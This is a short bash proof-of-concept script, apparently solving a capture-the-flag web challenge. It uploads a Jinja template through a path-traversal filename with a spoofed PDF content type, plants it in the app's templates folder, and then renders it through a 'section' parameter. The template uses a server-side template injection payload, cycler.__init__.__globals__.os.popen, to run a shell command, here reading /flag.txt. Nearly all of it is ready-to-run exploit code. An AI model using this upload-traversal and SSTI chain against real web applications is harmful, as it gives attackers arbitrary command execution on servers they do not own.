#!/bin/bash
# Ntikuma Codes - upload traversal into templates + Jinja SSTI
TARGET="${1:?usage: ./poc.sh <host:port>}"

# 1. directory-existence oracle: success flash = subdirectory exists, danger flash = it does not
# 2. route through the real subdirectory (images) and back out into the app tree
printf '{{ cycler.__init__.__globals__.os.popen("cat /flag.txt").read() }}' > pwn.html
curl -s -F 'cv=@pwn.html;type=application/pdf' \
     -F 'filename=images/../../templates/pwn.html' \
     "http://$TARGET/upload"
# 3. render the planted template through the unsandboxed section parameter
curl -s "http://$TARGET/?section=pwn"
